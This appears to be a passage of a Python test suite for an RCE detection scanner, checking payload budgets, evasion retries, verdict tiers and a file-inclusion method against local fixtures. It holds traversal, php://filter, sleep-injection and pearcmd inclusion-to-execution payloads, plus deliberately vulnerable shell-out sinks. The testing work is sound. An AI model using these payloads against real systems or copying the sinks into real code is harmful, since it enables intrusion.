        records = [_boolean_record(environment=env) for env in ("unix", "windows")]
        for config in ({}, {"probe_depth": "quick"}, {"max_safety": "stateful"}):
            gen = RCEKit()
            estimate = gen.estimate_detection_probes(records, ["boolean"], config)
            run = RCEKit()
            targets = BooleanTargets()
            with local_target(targets.evaluating) as base:
                run.run_detection(records, url=f"{base}/s?q=FUZZ", methods=["boolean"],
                                  config=dict(config), timeout=15)
            with self.subTest(config=tuple(sorted(config.items()))):
                self.assertEqual(estimate, run.delivered_probes)


class PayloadBudgetTestCase(unittest.TestCase):
    """`--max-payloads` bounds requests, and it used to be checked after they
    had been sent.

    The cap was measured against the number of result *rows*. For a per-probe
    method those are the same number, so nothing showed. An aggregate method is
    one row however many probes it costs, so the whole series went out first
    and the cap noticed afterwards: at `--max-payloads 1`, `time` sent 12,
    `deser` 15 and `boolean` 27, while the cost line printed before any traffic
    said 1. That line is the only thing an operator bounding a monitored
    engagement has to go on, and it was wrong in the direction that matters.
    """

    @staticmethod
    def _still(method, path, params, headers, body):
        return (200, "<html><body><ul><li>a</li></ul></body></html>")

    def _record(self, **overrides):
        overrides.setdefault("context", "raw")
        return make_record(**overrides)

    def _run(self, methods, cap, config=None):
        gen = RCEKit()
        config = dict(config or {})
        config.setdefault("time_base", 0.2)
        with local_target(self._still) as base:
            results = gen.run_detection(
                [self._record()], url=f"{base}/s?q=FUZZ", methods=list(methods),
                config=config, max_payloads=cap, timeout=10)
        return gen, results

    def _estimate(self, methods, cap, config=None):
        config = dict(config or {})
        config.setdefault("time_base", 0.2)
        return RCEKit().estimate_detection_probes(
            [self._record()], list(methods), config, max_payloads=cap)

    def test_no_method_sends_more_requests_than_the_cap(self):
        """The whole claim, swept rather than sampled: every method this
        environment can run without a callback host or a write path, alone and
        mixed, at caps above and below what each one needs."""
        runnable = [name for name, cls in rcekit.DETECTION_METHODS.items()
                    if not cls.needs_oob_host and not cls.gated_by_config]
        self.assertGreaterEqual(len(runnable), 5, runnable)
        combinations = [[name] for name in sorted(runnable)] + [sorted(runnable)]
        for methods in combinations:
            for cap in (1, 3, 5, 12, 30):
                with self.subTest(methods=",".join(methods), cap=cap):
                    gen, _results = self._run(methods, cap)
                    self.assertLessEqual(
                        gen.delivered_probes, cap,
                        f"{','.join(methods)} sent {gen.delivered_probes} requests "
                        f"under --max-payloads {cap}")

    def test_an_aggregate_method_alone_is_bounded(self):
        # The three that overran, named so a regression says which one came
        # back rather than only that something did.
        for method, sent_before in (("time", 12), ("deser", 15), ("boolean", 27)):
            with self.subTest(method=method):
                gen, _results = self._run([method], 1)
                self.assertLessEqual(gen.delivered_probes, 1,
                                     f"{method} used to send {sent_before} here")

    def test_requests_an_aggregate_method_spent_are_charged_to_the_budget(self):
        """Rows were the wrong meter in a second way.

        A series the budget abandons costs requests and produces no row at all,
        so a cap counted in rows left the next carrier the same allowance and
        it fired again -- `time` at `--max-payloads 5` sent 4 requests per
        carrier with the cap never moving. And in a mixed run the per-probe
        method never saw what the aggregate one had already spent."""
        gen, _results = self._run(["time", "reflected"], 5)
        self.assertLessEqual(gen.delivered_probes, 5)
        gen, _results = self._run(["boolean", "eval"], 30)
        self.assertLessEqual(gen.delivered_probes, 30)

    def test_the_cost_line_matches_the_traffic_under_a_cap(self):
        """The estimate and the run make the same decision, or the audit is
        noise. Uncapped it stays a floor by documented design -- a wave a
        method picks after seeing its own timings cannot be predicted from
        here -- so this is asserted exactly where the operator reached for a
        bound."""
        for methods in (["boolean"], ["deser"], ["reflected"], ["boolean", "eval"]):
            for cap in (1, 5, 30):
                with self.subTest(methods=",".join(methods), cap=cap):
                    gen, _results = self._run(methods, cap)
                    self.assertEqual(self._estimate(methods, cap), gen.delivered_probes)


class BudgetCountsEveryRequestTestCase(unittest.TestCase):
    """The meter has to see every request the target receives.

    `delivered_probes` is what `--max-payloads` is spent against, so anything
    that reaches the target without incrementing it is traffic outside the
    bound. An evasion retry was exactly that: measured at `--max-payloads 5
    --evade high` against a filter that refuses whitespace, the target received
    12 requests and the run recorded 5.
    """

    @staticmethod
    def _refuses_whitespace(received):
        def route(method, path, params, headers, body):
            value = params.get("cmd", "")
            received.append(value)
            if any(char in value for char in (" ", "	", chr(10))):
                return (403, "<html>403 blocked</html>")
            return (200, f"out: {value}")
        return route

    def _run(self, cap, evade):
        received = []
        gen = RCEKit()
        with local_target(self._refuses_whitespace(received)) as base:
            gen.run_detection(
                [make_record(environment="unix", context="raw")],
                url=f"{base}/x?cmd=FUZZ", methods=["reflected"],
                config={"evade": evade}, max_payloads=cap, timeout=10)
        # One payload-free control per run, which the cap has never covered.
        return gen, len(received) - 1

    def test_the_counter_matches_what_the_target_received(self):
        for cap in (1, 2, 3, 5, 8, 12, 20):
            for evade in ("none", "low", "high"):
                gen, delivered = self._run(cap, evade)
                with self.subTest(cap=cap, evade=evade):
                    self.assertEqual(
                        gen.delivered_probes, delivered,
                        "requests reached the target without being counted")

    def test_evasion_retries_stay_inside_the_cap(self):
        # 10 and 23 are in the sweep deliberately: they are where a budget
        # checked once before the ladder, rather than per rung, let one refused
        # probe spend three requests and overshoot by one.
        for cap in (1, 2, 3, 5, 8, 10, 12, 20, 23):
            for evade in ("low", "high"):
                gen, delivered = self._run(cap, evade)
                with self.subTest(cap=cap, evade=evade):
                    self.assertLessEqual(
                        delivered, cap,
                        f"--evade {evade} put {delivered} probes on the target under "
                        f"--max-payloads {cap}")

    def test_one_probe_may_be_retried_at_more_than_one_rung(self):
        """Non-vacuity, and the reason the budget is checked per rung rather
        than once before the ladder: a refused probe is retried at `low` and
        again at `high`, so one probe can cost three requests. Checked at the
        call site alone, that overshot the cap by one -- 11 requests against
        `--max-payloads 10 --evade high`."""
        gen, _delivered = self._run(None, "high")
        self.assertGreater(gen.escalated_probes, 0, "nothing was ever retried")

    def test_the_audit_counts_deliveries_rather_than_rows(self):
        """`sent N probes` is a claim about what the target received.

        Rows are the same number for a method that answers from each probe,
        which is why it read true for so long. An aggregate method reports one
        row for a whole series, so a `time` run that put 20 requests on the
        target announced 5 -- and a measurement the budget declined announced
        one probe for traffic that never left."""
        source = (REPO_ROOT / "rcekit.py").read_text(encoding="utf-8")
        self.assertIn("sent {generator.delivered_probes} probes", source,
                      "the detection summary counts result rows as sent probes")


class WholeSeriesBudgetTestCase(unittest.TestCase):
    """A budget may stop a series; it may never cut one in half.

    Where each probe carries its own verdict, the probes that went out keep
    theirs and the rest are simply not sent. Where only the series answers,
    part of one is not a weaker answer but a wrong one -- and wrong in the
    direction this tool exists to prevent, because `time` reports `negative`
    from a screen with no regression behind it and from a regression short of
    four samples, and a truncated `boolean` series reaches `negative` once its
    connectives fall under the pair floor.
    """

    @staticmethod
    def _still(method, path, params, headers, body):
        return (200, "<html><body><ul><li>a</li></ul></body></html>")

    def _run(self, methods, cap):
        gen = RCEKit()
        with local_target(self._still) as base:
            results = gen.run_detection(
                [make_record(context="raw")], url=f"{base}/s?q=FUZZ",
                methods=list(methods), config={"time_base": 0.2},
                max_payloads=cap, timeout=10)
        return gen, results

    def test_a_budget_too_small_for_a_verdict_never_reports_negative(self):
        for method in ("time", "boolean"):
            with self.subTest(method=method):
                gen, results = self._run([method], 1)
                self.assertGreater(gen.budget_held_series, 0)
                self.assertNotIn("negative", {r["verdict"] for r in results},
                                 f"{method} judged a series it could not afford to fire")

    def test_an_abandoned_measurement_leaves_a_row_rather_than_a_silence(self):
        """Dropping it silently let the *other* carriers describe the run, and
        the other carriers are the ones with nothing to find.

        Measured at `--max-payloads 12` against a sink that honours an injected
        sleep: the unix carrier's regression was abandoned for budget, a
        windows carrier's honest "no separator delayed" was the only row left,
        and the run reported `negative` for a target that was vulnerable.
        `inconclusive` is what an abandoned measurement is in the word the tool
        already uses, and it outranks `negative` in the run verdict, so one
        held-back measurement stops the whole run reading clean."""
        gen, results = self._run(["boolean"], 3)
        self.assertGreater(gen.budget_held_series, 0)
        self.assertTrue(results, "a measurement was dropped without a trace")
        self.assertEqual({r["verdict"] for r in results}, {"inconclusive"})
        self.assertNotEqual(rcekit.overall_detection_verdict(results), "negative")
        self.assertIn("--max-payloads", results[0]["detail"])

    def test_the_run_says_which_measurement_it_declined_and_why(self):
        # A ladder that shrinks quietly is indistinguishable from a target with
        # nothing to find, which is why the risk tier names what it holds back
        # too.
        gen, _results = self._run(["boolean"], 3)
        named = " ".join(gen.budget_held_reasons)
        self.assertIn("boolean", named)
        self.assertIn("--max-payloads", named)

    def test_one_declined_measurement_is_counted_once(self):
        """`boolean` measures a context once however many environments share
        it, so the carriers after the first build nothing. Counting those as
        held back reported one declined measurement three times."""
        gen = RCEKit()
        records = [make_record(context="raw", environment=env)
                   for env in ("unix", "windows", "powershell")]
        with local_target(self._still) as base:
            gen.run_detection(records, url=f"{base}/s?q=FUZZ", methods=["boolean"],
                              config={}, max_payloads=3, timeout=10)
        self.assertEqual(gen.budget_held_series, 1)

    def test_a_per_probe_method_is_truncated_rather_than_declined(self):
        """The other half. `deser` decides per probe, so a budget that stops it
        early costs the probes not sent and nothing else -- declining it
        outright would throw away answers it had already earned.

        What makes that safe is `deser`'s own guard rather than luck: its shape
        oracle is a differential across four forms, and a carrier left holding
        fewer than four says so instead of reading the ones it has. So a cap
        that cuts a carrier in half produces an `inconclusive` for that carrier
        and leaves the complete ones alone -- never a `negative` inferred from
        evidence that was not gathered."""
        gen, results = self._run(["deser"], 5)
        self.assertEqual(gen.delivered_probes, 5)
        self.assertEqual(gen.budget_held_series, 0)
        self.assertTrue(results, "the budget declined a method that answers per probe")
        self.assertIn("inconclusive", {r["verdict"] for r in results},
                      "a carrier the cap cut short answered from partial evidence")
        # And the complete carriers still answer, so truncation costs coverage
        # rather than the whole method.
        self.assertIn("negative", {r["verdict"] for r in results})

    @staticmethod
    def _sleeping_sink():
        """A real command-injection sink: it runs what is chained onto it, and
        counts how often it was made to sleep.

        A still fixture cannot show the bug this guards. `time` answers
        `negative` there whatever the budget does, because no separator delayed
        and that is the truth -- so a partial series and a complete one agree,
        and a test built on it passes while the tool reports a vulnerable
        target as clean."""
        slept = []

        def route(method, path, params, headers, body):
            value = params.get("q", "")
            match = re.search(r"sleep\s+([0-9.]+)", value)
            # No separator required. A unix carrier also probes the shape where
            # the value *is* the command, and a sink that honours only a
            # chained one leaves those probes legitimately undelayed -- so the
            # sweep below would have been asserting against honest negatives
            # rather than against the bug.
            if match:
                slept.append(1)
                time.sleep(min(float(match.group(1)), 2.0))
            return (200, "<html><body>ok</body></html>")

        return route, slept

    def _sleep_run(self, cap):
        gen = RCEKit()
        route, slept = self._sleeping_sink()
        with local_target(route) as base:
            results = gen.run_detection(
                [make_record(context="raw")], url=f"{base}/s?q=FUZZ",
                methods=["time"], config={"time_base": 0.3},
                max_payloads=cap, timeout=15)
        return gen, results, len(slept)

    # What `time` says when its screen found nothing to regress on. True of a
    # `cmd.exe` carrier against a POSIX sink; a lie about a unix carrier here,
    # where the sink demonstrably sleeps.
    NO_DELAY = "no command separator produced a delay"

    def test_a_budget_never_makes_a_delaying_target_look_like_a_still_one(self):
        """The bug this rule exists for, and one I put there myself.

        The screen wave fit the budget and the regression did not, so the loop
        broke out and built a verdict from screen probes alone -- `negative`,
        "no command separator produced a delay", against a sink that really did
        delay. At `--max-payloads` 4 and 12.

        Asserted on that sentence rather than on the run's verdict, because the
        verdict depends on a slope fitted to real timings and would make this
        flaky on a loaded machine. Whether the *screen* saw a 0.3s sleep is not
        a close call. Swept rather than sampled: the window opens only where
        the budget lands between one wave and the next."""
        for cap in (2, 4, 6, 8, 10, 11, 12, 13, 14, 16, 20):
            gen, results, slept = self._sleep_run(cap)
            with self.subTest(cap=cap):
                self.assertLessEqual(gen.delivered_probes, cap)
                for result in results:
                    if result["environment"] != "unix":
                        continue
                    self.assertNotIn(
                        self.NO_DELAY, result["detail"],
                        f"--max-payloads {cap} left a unix carrier reporting that nothing "
                        f"delayed, against a sink that slept {slept} time(s)")

    def test_the_sink_those_caps_ran_against_really_does_delay(self):
        """Non-vacuity, and the shape that hid the bug in the first place: on a
        fixture that never delays, the sweep above passes while proving
        nothing."""
        gen, results, slept = self._sleep_run(None)
        self.assertGreater(slept, 0, "the fixture was never made to sleep")
        self.assertTrue([r for r in results if r["environment"] == "unix"],
                        "no unix carrier ran, so the sweep asserted nothing")
        self.assertEqual(gen.budget_held_series, 0,
                         "an uncapped run held a measurement back")

    def test_which_methods_answer_per_probe_is_read_from_the_class(self):
        """Not from a list of names. The answer already lives in the class: a
        method that overrides `confirm_each` has a per-probe answer to give."""
        per_probe = {name for name, cls in rcekit.DETECTION_METHODS.items()
                     if cls.decides_per_probe()}
        # `syntax` joins them: its answer is per *form*, and a form is a probe
        # group rather than the whole series, so it has a per-probe answer to
        # give for each one.
        self.assertEqual(per_probe, {"deser", "lookup", "oob", "syntax"})
        for name in ("time", "boolean"):
            with self.subTest(method=name):
                self.assertFalse(rcekit.DETECTION_METHODS[name].decides_per_probe())

    def test_one_rule_decides_a_budget_for_a_whole_series_method(self):
        """There were two: a floor checked before the first wave, and the wave
        check itself. They agreed on every outcome, so the floor was dead
        weight -- and it was the path that still dropped an abandoned
        measurement without a row, because the fix had gone into the other one.
        Two paths for one decision is how that happens."""
        source = (REPO_ROOT / "rcekit.py").read_text(encoding="utf-8")
        self.assertNotIn("min_series_probes", source,
                         "a second budget rule is back; one of the two will drift")
        self.assertEqual(source.count("abandoned = ("), 1,
                         "a series is abandoned from more than one place")


class FileIncludeTestCase(unittest.TestCase):
    """Reading a file the request named, and why it stops below execution.

    `file` writes a file and reads it back; `include` reads one it did not
    write. The asymmetry between their tiers is what these pin: a read has no
    value the target *computed*, so its evidence is a signature known in
    advance, and that is the evidence 3.8.0 demoted the chain's in-band verdict
    for. The ceiling is `file-read` and there is no path upward."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="php", context="raw",
                               mode="detection", category="detection")

    def _method(self, **config):
        config.setdefault("probe_depth", "full")
        return rcekit.FileInclude(self.gen, config)

    def _probes(self, **config):
        return self._method(**config).build_probes(self.rec, random.Random(3))

    def _observe(self, body, control=""):
        return Observation(status=200, body=body, control_body=control,
                           channels=[("response body", body)],
                           control_channels=[("response body", control)])

    # -- what it claims -------------------------------------------------------

    def test_the_ceiling_is_execution_and_the_question_is_still_its_own(self):
        # The two are different axes and this is the method where that matters.
        # `question` stayed `file-read` when the ceiling rose to `executed`: a
        # run stops asking a question once it is answered, so `execution` here
        # would skip this method on any target where execution was already
        # proven -- discarding a file read with its own remediation.
        self.assertEqual(rcekit.FileInclude.tier, rcekit.EXECUTION_TIER)
        self.assertEqual(rcekit.FileInclude.question, "file-read")
        self.assertEqual(set(rcekit.FileInclude.also_reports),
                         {"file-read", "file-write"})

    def test_the_read_rungs_stay_below_the_ceiling(self):
        # The ceiling rising does not promote the read rungs. Their evidence is
        # still a signature known in advance, which is why `file-read` exists.
        rows = {verdict for verdict, _h, _c, _x in rcekit.NON_EXECUTION_SECTIONS}
        for tier in ("file-read", "file-write"):
            self.assertIn(tier, rcekit.VERDICT_PRIORITY)
            self.assertIn(tier, rows, "a tier with no section renders nowhere")
        verdict = self._method().confirm(
            self._observe("Linux version 5.15.0-generic"), self._probes()[0])
        self.assertEqual(verdict.status, "file-read")

    # -- probe construction ---------------------------------------------------

    def test_the_signature_is_expected_and_the_path_is_forbidden(self):
        # Measured against vulhub php/inclusion: a sink that cannot open the
        # path echoes it back inside PHP's own warning, twice. An oracle asking
        # "did my string come back" would confirm on every probe against a
        # target that read nothing, so the path is the *forbidden* literal and
        # only the content signature decides.
        probe = self._probes()[0]
        self.assertEqual(probe.expected, "Linux version")
        self.assertIn("/proc/version", probe.forbidden)
        self.assertNotIn(probe.expected, probe.payload)

    def test_depth_is_swept_from_an_absolute_path_downward(self):
        payloads = {p.carrier: p.payload for p in self._probes()}
        self.assertEqual(payloads["plain/depth0"], "/proc/version")
        self.assertEqual(payloads["plain/depth3"], "../../../proc/version")

    def test_quick_depth_sends_fewer_climbs_than_full(self):
        self.assertLess(len(self._probes(probe_depth="quick")), len(self._probes()))

    def test_the_php_filter_wrapper_reads_through_base64(self):
        payloads = {p.carrier: p.payload for p in self._probes()}
        self.assertEqual(payloads["php_filter_base64/depth0"],
                         "php://filter/convert.base64-encode/resource=/proc/version")

    def test_a_sensitive_read_target_is_held_one_rung_up(self):
        # Proving a read needs recognisable content, not the target's account
        # names. The corpus gates credential-adjacent payloads the same way.
        self.assertEqual({p.expected for p in self._probes()}, {"Linux version"})
        self.assertIn("root:x:0:0:",
                      {p.expected for p in self._probes(max_safety="intrusive")})

    def test_an_unknown_wrapper_is_refused_rather_than_narrowing_the_run(self):
        # A typo that selected nothing would make a run that sent no probe read
        # exactly like one that tried them and came back clean.
        with self.assertRaises(ValueError) as caught:
            self._method(include_wrappers=("php_filtre",)).build_probes(
                self.rec, random.Random(1))
        self.assertIn("unknown include wrapper", str(caught.exception))

    def test_a_code_position_context_is_not_an_inclusion_sink(self):
        # A path arrives as a value. The contexts that carry the injected value
        # as code are not where a file-opening sink reads from.
        for context in sorted(rcekit.CODE_POSITION_CONTEXTS):
            record = make_record(environment="php", context=context,
                                 mode="detection", category="detection")
            self.assertFalse(self._method().applicable(record), context)

    def test_a_windows_climb_drops_the_drive_letter(self):
        record = make_record(environment="windows", context="raw",
                             mode="detection", category="detection")
        payloads = {p.carrier: p.payload
                    for p in self._method().build_probes(record, random.Random(3))}
        self.assertEqual(payloads["plain/depth0"], "C:" + chr(92) + "Windows"
                         + chr(92) + "win.ini")
        # A climb is relative to the sink's directory, so keeping the drive
        # letter would make it absolute again and the climb would test nothing.
        self.assertEqual(payloads["plain/depth2"],
                         (".." + chr(92)) * 2 + "Windows" + chr(92) + "win.ini")

    # -- the verdict ladder ---------------------------------------------------

    def test_content_absent_from_the_control_is_a_file_read(self):
        verdict = self._method().confirm(
            self._observe("Linux version 5.15.0-generic"), self._probes()[0])
        self.assertEqual(verdict.status, "file-read")
        self.assertIn("NOT execution", verdict.evidence)

    def test_content_in_the_control_too_is_inconclusive(self):
        # The near neighbour of the test above, and the one that matters: a page
        # that mentions the signature for its own reasons read no file.
        verdict = self._method().confirm(
            self._observe("Linux version 5.15.0", control="Linux version 5.15.0"),
            self._probes()[0])
        self.assertEqual(verdict.status, "inconclusive")

    def test_an_echoed_path_without_content_is_negative_not_a_read(self):
        # Exactly what the real target returns when it cannot open the path.
        warning = ("<b>Warning</b>: include(/proc/version): failed to open stream: "
                   "No such file or directory")
        self.assertEqual(
            self._method().confirm(self._observe(warning), self._probes()[0]).status,
            "negative")

    def test_an_echoed_path_beside_real_content_confirms_and_says_so(self):
        verdict = self._method().confirm(
            self._observe("include(/proc/version) warned; Linux version 5.15.0"),
            self._probes()[0])
        self.assertEqual(verdict.status, "file-read")
        self.assertIn("echoes the path", verdict.evidence)

    def test_a_delivery_failure_is_an_error_not_a_negative(self):
        verdict = self._method().confirm(
            Observation(status=None, body="timed out", control_body=""),
            self._probes()[0])
        self.assertEqual(verdict.status, "error")

    def test_base64_content_confirms_through_the_existing_peeling(self):
        # The php://filter wrapper needs no oracle of its own: the evidence
        # search already peels base64 runs of 16 characters or more.
        probe = next(p for p in self._probes() if p.carrier.startswith("php_filter"))
        blob = base64.b64encode(
            b"Linux version 5.15.167.4-microsoft-standard-WSL2 x").decode()
        self.assertEqual(
            self._method().confirm(self._observe(blob), probe).status, "file-read")

    # -- the gate the project mandates for a new method -----------------------

    def test_include_confirms_on_a_reading_sink_only(self):
        """`/vuln` opens the path and returns what it read; `/reflect` names the
        path back and reads nothing. The method must confirm on the former and
        never on the latter -- the direct false-positive gate, and the one the
        real target makes necessary, because its failure mode *is* echoing the
        path."""
        content = "Linux version 5.15.167.4-microsoft-standard-WSL2 (gcc 11.2.0)"

        def route(method, path, params, headers, body):
            # `local_target` hands params as plain strings, not lists:
            # indexing [0] here took the first *character* of the path.
            asked = params.get("file") or ""
            if path == "/vuln":
                # Stands in for `include $_GET['file']` on a readable path.
                if "proc/version" in asked:
                    return 200, content
                return 200, "Warning: include(" + asked + "): failed to open stream"
            return 200, "you asked for " + asked

        with local_target(route) as base:
            vuln = self.gen.run_detection(
                iter([self.rec]), url=base + "/vuln?file=FUZZ", methods=["include"],
                config={"probe_depth": "quick"})
            reflect = self.gen.run_detection(
                iter([self.rec]), url=base + "/reflect?file=FUZZ", methods=["include"],
                config={"probe_depth": "quick"})

        self.assertTrue([r for r in vuln if r["verdict"] == "file-read"],
                        "include must confirm against a sink that reads the path")
        self.assertFalse([r for r in reflect if r["verdict"] == "file-read"],
                         "a target that only names the file back must never confirm")
        self.assertFalse(
            [r for r in vuln + reflect if r["verdict"] == rcekit.EXECUTION_TIER],
            "include must never reach the execution tier")


class ObservedChannelKeepsTheTierTestCase(unittest.TestCase):
    """The observed channel moves *where* evidence appeared, not *what* it proves.

    `_observe_match` awarded `executed` to whatever reached it, which was true
    while every method that could reach it proved execution. `_observable`
    admits a result whose expected value is absent from the payload, and that
    was a proxy for "only execution produces this".

    `include` is the first method where the two come apart: a file's content
    signature is in no payload and is not computed either. A sink that merely
    queued a read, with an observed page that rendered the file, reported
    second-order EXECUTION against a target that executed nothing. These pin
    both directions, because a fix that stopped the false claim by dropping the
    true one would pass a test written only for the first."""

    @staticmethod
    def _queueing_target():
        """A sink that stores the path, and a page that renders the file."""
        queued = []

        def route(method, path, params, headers, body):
            if path.startswith("/queue"):
                queued.append(params.get("file") or "")
                return 200, "queued"
            if any("proc/version" in q for q in queued):
                return 200, "Linux version 5.15.0-generic"
            return 200, "nothing rendered yet"
        return route

    def test_a_second_order_file_read_is_a_file_read_and_never_executed(self):
        gen = RCEKit()
        record = make_record(environment="php", context="raw",
                             mode="detection", category="detection")
        with local_target(self._queueing_target()) as base:
            results = gen.run_detection(
                iter([record]), url=base + "/queue?file=FUZZ", methods=["include"],
                config={"probe_depth": "quick", "observe_url": base + "/rendered",
                        "observe_timeout": 2, "observe_poll": 0.5})
        read = [r for r in results if r["verdict"] == "file-read"]
        self.assertTrue(read, "the observed channel should still confirm the read")
        self.assertFalse([r for r in results if r["verdict"] == rcekit.EXECUTION_TIER],
                         "a file read on the observed channel is not execution")
        self.assertEqual(read[0]["observe_status"], "file-read")
        self.assertIn("NOT execution", read[0]["detail"])
        self.assertNotIn("computed", read[0]["detail"])

    def test_a_second_order_execution_still_reaches_executed(self):
        """The near neighbour, and the half a one-sided fix would break."""
        stored = []

        def route(method, path, params, headers, body):
            asked = params.get("q") or ""
            if path.startswith("/store"):
                stored.append(asked)
                return 200, "stored"
            out = ""
            for item in stored:
                pipe = sh_popen("echo " + item + " 2>&1")
                out += pipe.read()
                pipe.close()
            return 200, out

        gen = RCEKit()
        record = make_record(environment="unix", context="raw",
                             mode="detection", category="detection")
        with local_target(route) as base:
            results = gen.run_detection(
                iter([record]), url=base + "/store?q=FUZZ", methods=["reflected"],
                config={"probe_depth": "quick", "observe_url": base + "/render",
                        "observe_timeout": 2, "observe_poll": 0.5})
        executed = [r for r in results if r["verdict"] == rcekit.EXECUTION_TIER]
        self.assertTrue(executed, "a computed value on the observed channel is execution")
        self.assertEqual(executed[0]["observe_status"], "executed")
        self.assertIn("second-order execution", executed[0]["detail"])

    def test_the_awarded_tier_is_read_from_the_method_not_hardcoded(self):
        # The mechanism, so the two tests above cannot both pass by coincidence.
        gen = RCEKit()
        for tier in (rcekit.EXECUTION_TIER, "file-read", "evaluation-sink"):
            result = {"expected": "TOKEN", "payload": "x", "verdict": "negative",
                      "tier": tier}
            upgraded = gen._observe_match(
                result, [("response body", "TOKEN here")], [("response body", "")],
                "http://t.example/observed")
            self.assertTrue(upgraded)
            self.assertEqual(result["verdict"], tier)
            self.assertEqual(result["observe_status"], tier)


class IncludeWindowsDialectTestCase(unittest.TestCase):
    """`powershell` is a shell dialect, not a filesystem.

    The files a PowerShell sink can read are the Windows ones. The traversal
    builder treated both members of `WINDOWS_PATH_SINK_ENVS` alike from the
    start and the target lookup did not, so `--sink-env powershell` found no
    target, built no probe, and reported that nothing was tested -- against
    paths that were entirely right for it."""

    def setUp(self):
        self.gen = RCEKit()
        self.method = rcekit.FileInclude(self.gen, {"probe_depth": "quick"})

    def test_every_windows_dialect_reads_the_windows_catalogue(self):
        for dialect in sorted(rcekit.WINDOWS_PATH_SINK_ENVS):
            paths = [t["path"] for t in self.method._targets(dialect)]
            self.assertTrue(paths, f"{dialect} has no read target")
            self.assertTrue(all(p[1:3] == ":" + chr(92) for p in paths), paths)

    def test_unix_is_unaffected(self):
        self.assertEqual([t["path"] for t in self.method._targets("unix")],
                         ["/proc/version"])

    def test_a_powershell_sink_builds_probes_rather_than_testing_nothing(self):
        record = make_record(environment="windows", context="raw",
                             mode="detection", category="detection")
        method = rcekit.FileInclude(self.gen, {"probe_depth": "quick",
                                               "sink_env": "powershell"})
        self.assertEqual(method._sink_env(record), "powershell")
        self.assertTrue(method.applicable(record))
        probes = method.build_probes(record, random.Random(3))
        self.assertTrue(probes)
        # The climb is still the Windows one, which the builder already did.
        payloads = {p.carrier: p.payload for p in probes}
        self.assertEqual(payloads["plain/depth0"],
                         "C:" + chr(92) + "Windows" + chr(92) + "win.ini")
        self.assertEqual(payloads["plain/depth3"],
                         (".." + chr(92)) * 3 + "Windows" + chr(92) + "win.ini")


class IncludeExecutionRungTestCase(unittest.TestCase):
    """Reaching execution from an inclusion sink, and the three outcomes.

    The obvious route does not work on a default build: a wrapper carrying code
    needs `allow_url_include`, which PHP has defaulted off since 5.2 and which
    the measured target refused in its own words. What works is to make the sink
    include a script that *writes*, and hand that script arguments through the
    request — so this is a two-request proof like `file` and `write`, and the
    verdict comes from fetching the written file rather than from the write's
    own 200."""

    WRITE_URL = "http://t.example/{name}"

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="php", context="raw",
                               mode="detection", category="detection")

    def _method(self, **config):
        config.setdefault("probe_depth", "quick")
        config.setdefault("max_safety", "stateful")
        return rcekit.FileInclude(self.gen, config)

    def _exec_probes(self, **config):
        config.setdefault("include_write_url", self.WRITE_URL)
        return [p for p in self._method(**config).build_probes(self.rec, random.Random(3))
                if p.followup]

    def _observe(self, followup, control="", body="written"):
        return Observation(status=200, body=body, control_body=control,
                           followup_body=followup,
                           channels=[("response body", body)],
                           control_channels=[("response body", control)])

    # -- the gate --------------------------------------------------------------

    def test_nothing_is_built_until_a_write_back_url_is_named(self):
        # Gated on configuration rather than a rung, the way `file` and `write`
        # are: with nowhere to read the file back from there is no proof to be
        # had, and naming a tier to raise would answer a question nobody asked.
        self.assertEqual(self._exec_probes(include_write_url=None), [])
        self.assertTrue(self._exec_probes())

    def test_the_write_is_held_back_below_the_stateful_rung(self):
        # The method is `safe` and the shape is not, which is how `lookup`
        # splits its own rungs.
        self.assertEqual(rcekit.FileInclude.safety, "safe")
        held = self._exec_probes(max_safety="safe")
        self.assertEqual(held, [], "a write must not go out at the safe rung")
        self.assertTrue(all(p.safety == "stateful" for p in self._exec_probes()))

    def test_the_read_rungs_are_unaffected_by_the_write_url(self):
        reads = [p for p in self._method(include_write_url=self.WRITE_URL)
                 .build_probes(self.rec, random.Random(3)) if not p.followup]
        self.assertTrue(reads)
        # Every read probe still expects a declared file's signature. At the
        # stateful rung that is both targets, not just the default one.
        signatures = {t["signature"] for t in self.gen.include_read_targets["unix"]}
        self.assertTrue(all(p.expected in signatures for p in reads))
        self.assertIn("Linux version", {p.expected for p in reads})

    # -- what it sends ---------------------------------------------------------

    def test_the_probe_carries_a_computed_product_and_the_source_as_forbidden(self):
        probe = self._exec_probes()[0]
        self.assertTrue(probe.expected.isdigit())
        self.assertNotIn(probe.expected, probe.payload,
                         "the product must not be in the payload, only the expression")
        self.assertIn(probe.forbidden, probe.payload)
        self.assertTrue(probe.boundary, "a bare number needs digit fencing")

    def test_the_whole_query_string_is_the_payload_and_names_its_parameter(self):
        # register_argc_argv builds argv from the query string, so the script's
        # arguments sit outside the parameter carrying the traversal -- which is
        # why the payload writes that parameter's name rather than injecting
        # into its value.
        probe = self._exec_probes()[0]
        self.assertIn("config-create", probe.payload)
        self.assertIn("lang=", probe.payload)
        self.assertIn("pearcmd", probe.payload)
        renamed = self._exec_probes(include_write_param="language")[0]
        self.assertIn("language=", renamed.payload)
        self.assertNotIn("lang=../", renamed.payload)

    def test_the_followup_names_the_file_and_a_cleanup(self):
        probe = self._exec_probes()[0]
        self.assertTrue(probe.followup["url"].startswith("http://t.example/"))
        self.assertTrue(probe.followup["url"].endswith(".php"))
        self.assertIn(probe.followup["path"], probe.payload + ".php")
        self.assertIn("cleanup", probe.followup)

    def test_no_absolute_depth_is_built_for_the_write(self):
        # The climb is the point: it is how the sink reaches PEAR's directory.
        self.assertTrue(all("depth0" not in p.carrier for p in self._exec_probes()))

    def test_every_depth_writes_its_own_file_and_computes_its_own_product(self):
        """The depths share one read-back URL if they share a filename, and then
        a depth whose own include failed reads the file an earlier depth left.

        Measured before this was fixed: depth5, whose own response body said
        `Failed opening`, returned `executed` carrying depth3's product. The
        run's verdict about the target stayed right -- something did execute --
        but the map of which shapes the sink accepts did not, and that map is
        what `--confirm-depth every` promises and what each finding prints as
        its carrier. It is the defect 3.0.1 retired `reflected`'s `expr` shape
        for: a shape naming something it had not proved."""
        probes = self._exec_probes(probe_depth="full")
        self.assertGreater(len(probes), 1, "there is nothing to share with one probe")
        for field, label in ((lambda p: p.followup["url"], "follow-up URL"),
                             (lambda p: p.followup["path"], "written path"),
                             (lambda p: p.expected, "computed product")):
            seen = [field(p) for p in probes]
            self.assertEqual(len(set(seen)), len(seen),
                             f"two probes share a {label}, so one can confirm on "
                             f"the other's file")

    def test_a_depth_cannot_confirm_on_another_depth_s_written_file(self):
